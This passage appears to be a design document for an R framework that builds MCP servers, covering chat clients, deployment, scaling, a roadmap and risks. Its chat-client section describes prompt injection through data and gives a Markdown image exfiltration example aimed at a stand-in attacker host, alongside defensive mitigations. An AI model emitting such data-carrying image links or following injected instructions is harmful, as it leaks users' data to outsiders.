| Secrets exposed to the model          | Secrets come from environment variables or config, never from tool arguments or results.                                                                                                                                                     |

### Clients we build ourselves

A chat is outside `{mordew}`'s scope, but whoever builds one on top of a
`{mordew}` server needs to know why it differs from third-party clients, and
where it can still leak.

In Claude Code or Codex, we configure someone else's product, which ships
its own tools and reads other configuration sources: we can only remove
what its vendor lets us remove. In a chat we build, **we are the
client**. Our code (for example ellmer) calls the model API and sets the
tool list sent with every request:

- A model called through an API has no tools by default: no shell, no
  files. It can only request the tools declared in the request, here the
  `{mordew}` registry.
- Tools run in the client's code. A tool the model invents has no
  function behind it.
- Tools hosted by the model provider (web search, code execution) are
  only enabled if the request asks for them.
- Users cannot add connectors or MCP servers, and the system prompt is
  ours.

Three risks remain:

1. Tool results still go to the model provider.
2. Prompt injection through the data can still make the model misuse our
   own tools, hence argument validation and limits on the server side.
3. **The chat UI itself can leak data.** If it renders Markdown images, an
   injected instruction can make the model write an image whose URL
   carries data (`![](https://attacker.example/?d=...)`), and the browser
   sends it when loading the image. Such a chat must not load remote
   images or other remote resources from model output: render
   images as plain links or drop them, and set a Content Security Policy
   that only allows the app's own origin.

---

## Deployment

| Target                | Transport | How                                                                                                |
| --------------------- | --------- | -------------------------------------------------------------------------------------------------- |
| Local, desktop client | stdio     | `Rscript --no-init-file -e "pkg::run_mcp_server()"`, snippet from `mcp_client_config()`            |
| Docker                | HTTP      | `add_dockerfile()`, built on [dockerfiler](https://github.com/ThinkR-open/dockerfiler) as in golem |
| Posit Connect         | HTTP      | `add_connect()` writes `_server.yml` with `engine: mordew`; `rsconnect::deployAPI(".", contentCategory = "mcp")` |

### Posit Connect

Connect serves `{mordew}` packages through plumber2's `_server.yml`
standard, as it serves mcptools: the file's first line names the engine
package, and Connect calls that package's `launch_server(settings, host,
port)`, which serves until the process stops. `add_connect()` writes
`_server.yml` with `engine: mordew` at the package root and keeps it out
of the build; `mordew:::launch_server()` installs the deployed package
into a temporary library, then serves it over HTTP on the host and port
Connect gives, with its worker pool:

```r
mordew::add_connect()
rsconnect::deployAPI(
  ".",
  contentCategory = "mcp"
)
```

```bash
claude mcp add --transport http runlog https://connect.example.com/content/<guid>/mcp \
  --header "Authorization: Key <Connect API key>"
```

Connect authenticates the clients itself, with its API keys, and strips
the `Authorization` header before the request reaches the server: the
server runs without a token there. Checked on Connect 2026.06.1 with a
`{mordew}` package: `initialize`, `tools/list` and `tools/call` over
`/mcp`. rsconnect 1.6.0 creates the content, then fails to upload the
bundle with a 404; 1.12.0 deploys it. Until `{mordew}` is on CRAN,
Connect installs it from GitHub, which takes the
`Remotes: ThinkR-open/mordew` that `create_mordew()` writes in the
package's `DESCRIPTION`, and
`{mordew}` installed from GitHub (`pak::pak("ThinkR-open/mordew")`)
where you deploy: rsconnect records each dependency as it is installed
there.

### When a single process is enough

- **stdio**: never needs scaling. Each client spawns its own R process.
- **HTTP for one user, or with fast tools and little traffic**: one
  process is enough, as long as calls stay well under the timeouts.

Everything else, meaning several users at the same time or tools that
take seconds, needs asynchronous execution.

### Scaling an HTTP deployment

Because a process that runs tools itself runs one call at a time, there
are two ways to serve concurrent calls.

**A. Replicas behind a load balancer.** N identical R processes or
containers, behind nginx, Traefik or a Kubernetes Service. It works as
long as the HTTP transport stays stateless. The cost is memory: each
replica loads its own copy of the data. The replicas share the key that
signs the `requestState` of [`ask()`](#return-conventions) in
`MORDEW_STATE_KEY`, so that a retry may reach any of them.

```mermaid
flowchart LR
  C["MCP clients"] --> LB["Load balancer<br/>TLS, auth, least connections"]
  LB --> R1["R process 1<br/>run_mcp_server()"]
  LB --> R2["R process 2<br/>run_mcp_server()"]
  LB --> R3["R process N<br/>run_mcp_server()"]
```

**B. One asynchronous front, a pool of workers.** A single HTTP process
whose handler returns a promise instead of blocking, while tools run in a
pool of mirai daemons. The front keeps accepting requests while tools
compute; data can be loaded once per worker; there is a single container
to deploy.

```mermaid
flowchart LR
  C["MCP clients"] --> P["Reverse proxy<br/>TLS, auth"]
  P --> F["Async HTTP front<br/>nanonext handler answers a promise"]
  F --> W1["mirai worker 1"]
  F --> W2["mirai worker 2"]
  F --> W3["mirai worker N"]
```

**A + B.** Several replicas, each with its own worker pool, for large
deployments.

`run_mcp_server(transport = "http")` implements B with the HTTP server
of nanonext and mirai, and stdio runs on the same front. The front answers `initialize`, `ping` and the lists itself, so
that they never wait behind a tool, and hands each `tools/call`,
`resources/read`, `prompts/get` and `completion/complete` to a worker,
answering with a promise. The workers load the package before the server
serves. At most one call runs per worker; the others wait in a bounded
queue held by the front, which hands a call to mirai only when a worker
is free, so that mirai's timeout counts the run time and not the wait. A
call that finds the queue full gets a "busy, retry later" error at once;
a call that times out, or whose worker stops, gets an error too: an
`isError` result for a tool call, which the model reads, and a JSON-RPC
error -32603 for the others.

A worker that stops, killed or crashed during a call, is replaced at
once: the replacement takes the front's library paths through `R_LIBS`
and loads the package on its first call.

Not handled yet: a worker that ignores the interrupt at its timeout
(compiled code), and
per-tool limits.

### Load balancer checklist

- **Algorithm**: least connections rather than round-robin, because call
  durations vary widely and each process (or worker) runs one call at a
  time.
- **Health check**: on `GET /health`, which `{mordew}`'s front answers.
- **Timeouts**: align the proxy timeouts with the longest tool. nginx's
  `proxy_read_timeout` defaults to 60 seconds; a longer tool ends in a 504.
- **Origin**: the proxy must forward the original `Origin` header, so
  that the server can check it.
- **Authentication and TLS**: at the proxy (OAuth or OIDC).
- **Sticky sessions on the `MCP-Session-Id` header**: a replica keeps
  the sessions it opened, and answers 404 to the others, which makes the
  client open a new one. Tools must still keep no state in memory.

### Containers

`add_dockerfile()` builds on
[dockerfiler](https://github.com/ThinkR-open/dockerfiler)'s
`dock_from_desc()`, the same way golem does: it installs the package's
dependencies, then the package, and adds what a server needs:

- a non-root user, `mordew`
- the port, 8080 by default
- a health check that reads `GET /health` with base R, so the image needs
  no curl
- a start on `0.0.0.0` through `mordew::run_mcp_server()`, whatever the
  package's own `run_mcp_server()` takes, with the token of
  `MORDEW_TOKEN`; without one,
  for instance behind a proxy that authenticates, it warns at start-up

What it adds for `runlog`, after the lines from dockerfiler:

```dockerfile
RUN useradd --create-home mordew
USER mordew
EXPOSE 8080
HEALTHCHECK CMD Rscript -e 'readLines("http://127.0.0.1:8080/health", warn = FALSE)'
CMD ["Rscript", "-e", "mordew::run_mcp_server('runlog', transport = 'http', host = '0.0.0.0', port = 8080)"]
```

```bash
docker build -t runlog .
docker run -e MORDEW_TOKEN=... -p 8080:8080 runlog
```

Two things to know:

- **`add_dockerfile()` needs dockerfiler 1.0.1 or later.** It computes
  the system requirements with pak, `{mordew}` from `Remotes` included,
  and runs every install with `options(warn = 2)`, so a failed install
  fails the build.
- **The package's `Suggests` are installed too**, though a server does not
  need them: `pkgload` pulls `fs`, which needs `libuv1-dev`.

### Container checklist

- **Bind to `0.0.0.0`.** A server listening on `127.0.0.1` is
  unreachable from outside the container.
- **Non-root user**, read-only root file system, only temporary
  directories writable.
- **Health check** on a dedicated endpoint (see the load balancer
  checklist).
- **Secrets and model API keys** come from environment variables or a
  secret store, never baked into the image.
- **Configuration** through environment variables: `MORDEW_TOKEN`.
- **stdout is reserved for the protocol in stdio mode.** The server
  diverts what a tool prints to stderr, but anything written to stdout
  before it starts (a `.Rprofile`, a noisy `.onLoad()`) corrupts the
  JSON-RPC stream; logs go to stderr or to a file.
- **Pinned versions**: R version, `renv.lock`, base image digest.
- **Resource limits** (CPU, memory) per container, sized to the worker
  pool.
- **Restricted network egress**, as described in the security model.

---

## Relationship with golem

- Same philosophy: a package, `dev/` scripts, conventions over configuration.
- Same tooling where possible: dockerfiler.

---

## Roadmap and task list

Phases 0 to 3, the proof of concept, are built: tools over stdio and
HTTP, the testing toolkit, and deployment to Docker and Posit Connect.
What is left to publish it comes first; what follows is a direction,
not a commitment. The aim is to make `{mordew}` an MCP SDK as well as a
framework.

### Publish the proof of concept

Checks rather than code: each needs the repository public or a real
instance.

- [x] Open the repository
- [x] Deploy a package made with `{mordew}` on a real Posit Connect, and connect a client to it
- [x] Turn on the `R-CMD-check` and `format-check` workflows
- [ ] Run the evals workflow on a real CI job: the `claude` CLI on the runner, and a missing `ANTHROPIC_API_KEY` secret, are untested
- [x] Build a Docker image with `Remotes: ThinkR-open/mordew`, its system requirements computed by pak

### Before each release

- [ ] Re-check the client restriction options: they change quickly. Manual for now (Claude Code flags checked with 2.1.331 on 2026-11-24); automating it is in the list below

### Later, beyond the proof of concept

The production features below wait until the proof of concept has been
tried by others.

- [ ] `inst/mordew/config.yml` in the package template: transport, port, workers, limits, audit log
- [ ] Worker pool configuration: size, memory, data loaded at start-up
- [ ] A timeout per tool (`@mcpLimit seconds`), stopping a worker that ignores the interrupt at its timeout (compiled code), and resource limits
- [ ] Rows per session on top of rows per call: `@mcpLimit rows` caps one call, and a model can split its request to get around it
- [x] `mordew::report_progress()`
- [x] `mordew::log_message()` and `logging/setLevel`
- [x] Resource subscriptions: `resources/subscribe`, `resources/unsubscribe`, `mordew::notify_resource_updated()`, and the stream of a GET
- [x] Cancellation that stops the worker
- [x] Tasks of the 2025-11-25 utility: `@mcpTask`, `tasks/get`, `tasks/result`, `tasks/cancel`, `tasks/list`, time to live, tasks tied to the session, status notifications, progress and logs until the task ends
- [ ] Tasks, the rest: a task store shared by replicas, handle checks, and `expect_task()`
- [x] `@mcpConfirm` and `@mcpElicit`, resolved before the tool runs; `elicit_url()` and `/elicitation/complete`; `call_tool(answer = )` to test them
- [x] Questions that depend on the run, under Multi Round-Trip Requests (2026-07-28): `ask()`
- [ ] Deployment guide for replicas behind a load balancer (architecture A), with nginx and Kubernetes examples
- [ ] Load tests: concurrent users, slow tools, timeouts, queue saturation
- [ ] Check that tools keep no in-memory state (a contract test)
- [ ] Generated `docker-compose.yml`: MCP server and reverse proxy
- [ ] Audit log, with queue time and run time
- [ ] Session-scoped object store, if the prototype shows it is needed
- [ ] OpenTelemetry spans of the server itself, beyond `trace_context()`
- [ ] Kubernetes manifests example
- [ ] Redaction hook and output policies
- [ ] Automate the restriction check: a separate CI job starts the session that `mcp_client_config("claude_code")` writes and checks that the model only gets the server's tools. It needs the `claude` CLI and an API key in the repository secrets, and costs a request per run. To verify first: that the session's `stream-json` init message lists its tools
- [ ] Launch the session of `run_dev(client = "claude")` when the R console is itself a terminal, as in VS Code with vscode-R. To test first: `system("claude")` from the console, and `isatty(stdin())` to tell it from Positron, whose console is not a terminal
- [ ] Extreme values for arrays and objects in `expect_hostile_safe()`
- [ ] A way to allow a reviewed call in `check_tools()`, such as `system2()` with fixed arguments, once a real tool needs one

### Phase 4: specification coverage, conformance and SDK

- [x] `add_prompt()`: prompt file, prompt template in `inst/mordew/prompts/`, test file
- [x] Handler for `resources/templates/list`
- [x] Handlers for `prompts/list` and `prompts/get`
- [x] Resources that return a table, JSON or an image, through `@mcpReturns`
- [x] `read_resource()`, `expect_resource()`
- [x] `get_prompt()`, `expect_prompt()`
- [x] 2026-07-28 core: the version and the client capabilities in the `_meta` of each request, `server/discover`, `resultType`, `serverInfo` in `_meta`, per-request log levels, -32602 for a resource not found, tools in the order of the registry
- [x] Cacheable results: `ttlMs` and `cacheScope` on lists and resource reads
- [x] `Mcp-Method` and `Mcp-Name` headers, with `HeaderMismatchError`
- [x] `x-mcp-header` on tool parameters: `@mcpHeader` mirrors a parameter into an `Mcp-Param` HTTP header
- [x] JSON Schema 2020-12 keywords in the input schema of a tool: `@mcpSchema`
- [x] Tool icons (`icons`): `@mcpIcon`; the server takes its title, description and website from its DESCRIPTION
- [x] Server icons in `serverInfo`: `@mcpIcon` in the documentation of the package, or `mcp_server(icons = )`
- [x] Serve 2025-11-25 and 2026-07-28 clients side by side, request by request
- [x] 2026-07-28 questions to the user through Multi Round-Trip Requests: `@mcpConfirm`, `@mcpElicit` and `elicit_url()` answer with `resultType: "input_required"`
- [x] 2026-07-28 tasks: the `io.modelcontextprotocol/tasks` extension
- [x] `subscriptions/listen`: resource updates and task status for 2026-07-28 clients
- [x] 2026-07-28 over HTTP: a closed response stream cancels its request
- [x] Structured output: `@mcpOutput`, `structuredContent` validated against the schema, and `expect_structured_output()`
- [x] Completion: `@mcpComplete` for prompt arguments and URI template variables
- [x] Rate limiting of completion requests, which the specification asks for (SHOULD, and MUST in its security section)
- [x] Sampling before a tool runs: `@mcpSample`, for 2025-11-25 and 2026-07-28 clients
- [x] Prompts of content blocks: images, audio, resource links and embedded resources
- [x] The official conformance suite: `dev/conformance.R`, every check of 2025-11-25 and every scored check of 2026-07-28
- [x] Questions while a function runs: `ask()`, `input_form()`, `input_sample()`, `input_roots()`, `can_ask()`, with a signed `requestState` for 2026-07-28
- [x] OpenTelemetry trace context propagation from `_meta`: `trace_context()`
- [x] Conformance test suite for both revisions, with `expect_conformance()`
- [x] Export a public SDK API, kept stable from then on: a server written in a script, `mcp_server()`, served over stdio and HTTP
- [x] Declare tools in code as well as with roxygen: `mcp_tool()`, `mcp_resource()`, `mcp_prompt()`
- [x] Export the stdio client: `mcp_client()`, `mcp_request()`, `mcp_close()`

### Phase 5: extensions

- [ ] MCP Apps: `@mcpApp`, htmlwidgets rendered inline, self-contained HTML
- [ ] Skills over MCP: skills shipped in `inst/mordew/skills/`
- [ ] Change notifications through `subscriptions/listen`, if dynamic registries need them

### Phase 6: documentation and launch

- [ ] Vignettes: getting started, writing tool descriptions, testing, security, deployment
- [ ] Publish the pkgdown site
- [ ] `runlog`, a demo package built with `{mordew}` on a fake running log (distance, elevation gain, pace, surface), in its own repository
- [ ] Hex sticker
- [ ] Blog post and conference talk
- [ ] A stable release on CRAN
- [ ] Ask the MCP SDK Working Group to list `{mordew}` as an official SDK

---

## Design decisions

- **The registry is generated, not introspected at runtime.** An
  installed package keeps no roxygen comments (R drops them at install
  time), so there is nothing to introspect at runtime; and a committed
  registry makes the security boundary — the tool list — reviewable in
  every diff.
- **Types are explicit tags whose content is an R expression** (see
  [Writing a tool](#writing-a-tool)).
- **`{mordew}` ships no chat.** A chat is a separate product and talks
  to a `{mordew}` server through MCP, like any client.
- **`{mordew}` ships its own protocol layer**, server and stdio client
  (see [Why not build on mcptools](#why-not-build-on-mcptools)).
- **Evals have their own runner, without
  [vitals](https://vitals.tidyverse.org/).** An eval checks tool calls,
  not a text answer: the tool, and each argument on its own terms,
  through a Claude Code session restricted to the server (see
  [Testing strategy](#testing-strategy)). That fits in a few functions of
  `{mordew}`; vitals stays out until its log viewer is worth the extra
  dependency.
- **One package.** Runtime `Imports` stay minimal — what
  `run_mcp_server()` executes: jsonlite for the protocol, and mirai,
  nanonext, promises and later for the front and its workers. The development and testing tooling (testthat,
  pkgload, processx, dockerfiler…) lives in `Suggests`, installed on a
  development machine with `mordew::install_dev_deps()`, the golem
  pattern.
- **Default architecture for HTTP: the worker pool (B).**
  `run_mcp_server(transport = "http")` runs one, and replicas of it
  behind a load balancer (A + B) stay possible.
- **A generated package depends on `{mordew}` at runtime**, as golem
  apps depend on golem. The deciding argument is security: validation,
  limits and serialisation are load-bearing, and a fix to them must
  reach every deployed server through an update of `{mordew}`, never
  through regenerating and re-releasing each package. The generated
  registry stays declarative data; everything that executes is
  imported. The costs are accepted: `{mordew}` must be on CRAN before
  any package built with it is, and every user installs `{mordew}`'s
  dependencies. Until then, a package installs it from GitHub with the
  `Remotes: ThinkR-open/mordew` that `create_mordew()` writes.

  A `{mordew}` package should pass `R CMD check --as-cran`: evals and
  `dev/` in `.Rbuildignore`, round-trip tests through a subprocess
  skipped on CRAN, examples that never start a blocking server, small
  example data.

- **`{mordew}` speaks MCP 2025-11-25.** It is what clients send today:
  Claude Code 2.1.251 and 2.1.330 both open with `initialize` and
  `protocolVersion: 2025-11-25` (checked on 2026-11-22). 2026-07-28
  requests are served side by side, request by request, and both
  revisions pass the official conformance suite (`dev/conformance.R`).

---

## Risks

| Risk                               | Why it is serious                                                                                                                                                             | Mitigation                                                                                                                                                                                     |
| ---------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Overlap with Posit's tooling       | Posit maintains the whole stack (ellmer, mcptools, shinychat, Connect), and FastMCP 1.0 was absorbed into the official Python SDK.                                            | Focus on what mcptools does not cover (project structure, testing, production outside Connect).                                                                                                |
| The MCP specification changes fast | [Posit describes MCP](https://tidyverse.org/blog/2025/07/mcptools-0-1-0/) as a recent and rapidly evolving framework, and following it is `{mordew}`'s own work, since it ships its own protocol layer. | Keep the protocol layer thin, and test it through a client written by others, the MCP Inspector. |
| Maintenance cost                   | Open source means issues, support and upgrades.                                                                                                                               | Keep the scope small and the protocol layer thin, welcome contributors early.                                                                                                                  |
| Unclear adoption                   | Real use cases still have to be collected.                                                                                                                                    | Build the prototype on real use cases before the first release.                                                                                                                                |
| Flaky, costly evals                | Models are not deterministic, and every eval run costs tokens.                                                                                                                | Thresholds, several runs per case, a separate CI job.                                                                                                                                          |
| A blocking server in production    | A process that runs tools itself runs one call at a time; one slow call blocks every user.                                                                                    | Asynchronous execution over HTTP: a mirai worker pool (B), with a timeout per call and a bounded queue; replicas behind a load balancer (A) on top.                                            |

---

## About the name

`{mordew}` is the city in Alex Pheby's novel of the same name, where God is
dead and his corpse lies in the catacombs beneath the streets, while the
Living Mud spawns half-formed, short-lived creatures. A golem is clay
brought to life by words; `{mordew}` is mud that spawns life. In French, the
name sounds like _mordieu_, an old oath meaning "by God's death".

---

## References

- [mcptools](https://posit-dev.github.io/mcptools/) and [`mcp_server()` reference](https://posit-dev.github.io/mcptools/reference/server.html)
- [R and the Model Context Protocol](https://tidyverse.org/blog/2025/07/mcptools-0-1-0/), tidyverse blog
- [mcpr (devOpifex)](https://github.com/devOpifex/mcpr)
- [mcpr (chi2labs)](https://chi2labs.github.io/mcpr/index.html)
- [plumber2mcp](https://github.com/armish/plumber2mcp)
- [mcplite](https://CRAN.R-project.org/package=mcplite)
- [shinychat: tool calling UI](https://opensource.posit.co/blog/2025-11-20_shinychat-tool-ui/)
- [FastMCP documentation](https://gofastmcp.com/docs) and [README](https://github.com/PrefectHQ/fastmcp)
- [RAppArmor](https://cran.r-project.org/web/packages/RAppArmor/index.html)
- [Model Context Protocol](https://modelcontextprotocol.io/)
- [Specification, 2026-07-28](https://modelcontextprotocol.io/specification/2026-07-28) and [its changelog](https://modelcontextprotocol.io/specification/2026-07-28/changelog)
- [Announcement of the 2026-07-28 specification](https://blog.modelcontextprotocol.io/posts/2026-07-28/)
